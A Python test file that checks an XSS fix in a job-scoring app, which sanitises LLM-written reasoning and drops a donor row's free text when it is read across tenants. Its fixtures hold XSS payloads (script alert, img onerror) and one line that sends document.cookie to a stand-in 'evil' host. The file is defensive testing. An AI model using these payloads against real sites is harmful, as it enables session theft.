"""MT-126 — XSS reproducer for the score-drawer trust boundary.

The drawer used to render ``ai_model_reasoning`` via
``dangerouslySetInnerHTML``. The fix replaces that with React's
default text-node escaping AND a server-side sanitiser at the
trust boundary so:

* Fresh LLM output never lands in the column with executable markup
  (``upsert_job_score`` calls :func:`strip_html` on write).
* Cross-tenant donor copies are sanitised on read
  (``load_donor_score`` strips any legacy HTML on the way out so a
  pre-fix donor row cannot infect the victim).

These tests exercise both halves of the defense.
"""

from __future__ import annotations

from typing import Any
from unittest.mock import AsyncMock, MagicMock

import pytest

from core.scoring.per_user import ScorePayload, upsert_job_score
from core.scoring.reuse import load_donor_score
from core.scoring.sanitisation import strip_html

# ---------------------------------------------------------------------------
# strip_html: unit-level invariants
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("payload", "expected"),
    [
        ("<script>alert(1)</script>", None),
        ("hello<script>alert(1)</script>world", "helloworld"),
        ("<img src=x onerror=alert(1)>", None),
        (
            "<p>Strong fit for <strong>backend</strong> roles.</p>",
            "Strong fit for backend roles.",
        ),
        ("plain text without markup", "plain text without markup"),
        ("", None),
        (None, None),
        ("<style>body{}</style>visible", "visible"),
        # Already-clean payload survives a second pass (idempotence).
        ("plain text", "plain text"),
    ],
)
def test_strip_html_neutralises_script_payloads(
    payload: str | None,
    expected: str | None,
) -> None:
    assert strip_html(payload) == expected


def test_strip_html_idempotent() -> None:
    """``strip_html(strip_html(x))`` matches ``strip_html(x)``."""
    raw = "<p>Hello <script>alert(1)</script>world</p>"
    once = strip_html(raw)
    twice = strip_html(once)
    assert once == twice == "Hello world"


# ---------------------------------------------------------------------------
# upsert_job_score: sanitises reasoning + tailoring on write
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_upsert_strips_script_from_reasoning() -> None:
    """A row landing with ``<script>`` in the reasoning persists plain text."""
    session = AsyncMock()
    captured: dict[str, Any] = {}

    async def _capture(stmt: Any) -> None:
        compiled = stmt.compile()
        captured["params"] = dict(compiled.params)

    session.execute = AsyncMock(side_effect=_capture)
    payload = ScorePayload(
        match_score=80,
        ai_model_reasoning="<script>alert(1)</script>Strong stack match.",
        tailoring_hint="<img src=x onerror=alert('xss')>copy this hint.",
    )
    await upsert_job_score(
        session,
        user_id="alice@example.com",
        job_id=42,
        payload=payload,
    )

    params = captured["params"]
    # Reasoning column never carries executable markup.
    assert "<script>" not in (params["ai_model_reasoning"] or "")
    assert "<img" not in (params["ai_model_reasoning"] or "")
    assert "alert(1)" not in (params["ai_model_reasoning"] or "")
    assert "Strong stack match." in params["ai_model_reasoning"]
    # Tailoring hint also stripped — the drawer renders it as plain
    # text but the column must not carry the surface.
    assert "<img" not in (params["tailoring_hint"] or "")
    assert "onerror" not in (params["tailoring_hint"] or "")
    assert "copy this hint." in params["tailoring_hint"]


# ---------------------------------------------------------------------------
# load_donor_score: sanitises on cross-tenant read
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_load_donor_score_drops_donor_free_text() -> None:
    """A donor row's free text never crosses tenants (MT-913).

    Stricter than stripping markup (MT-126): the donor's reasoning, hint,
    summary and evidence are dropped entirely, so neither injected HTML
    nor donor PII reaches the consumer's row.
    """
    session = AsyncMock()
    result = MagicMock()
    # Legacy row pre-MT-126: column carries an injection payload.
    legacy_row = {
        "match_score": 80.0,
        "penalty_score": 10.0,
        "risk_score": 5.0,
        "friction_score": 8.0,
        "unified_score": 70.0,
        "role_fit": 9.0,
        "stack_match": 8.5,
        "ai_depth": 7.0,
        "salary_potential": 6.5,
        "growth": 5.5,
        "ai_model_version": "anthropic/claude-haiku-4.5",
        "ai_model_reasoning": (
            "<script>fetch('//evil/'+document.cookie)</script>Solid backend match."
        ),
        "tailoring_hint": "<img src=x onerror=alert(1)>tailor this.",
    }
    result.mappings.return_value.first.return_value = legacy_row
    session.execute = AsyncMock(return_value=result)

    payload = await load_donor_score(session, donor_job_score_id=99)

    assert payload["ai_model_reasoning"] is None
    assert payload["tailoring_hint"] is None
    assert payload["reasoning_summary"] is None
    assert payload["match_evidence"] is None
    # Numeric columns pass through untouched.
    assert payload["match_score"] == 80.0
    assert payload["unified_score"] == 70.0


@pytest.mark.asyncio
async def test_load_donor_score_empty_when_donor_missing() -> None:
    """No-row → empty dict (race between find_donor and load)."""
    session = AsyncMock()
    result = MagicMock()
    result.mappings.return_value.first.return_value = None
    session.execute = AsyncMock(return_value=result)

    payload = await load_donor_score(session, donor_job_score_id=404)
    assert payload == {}
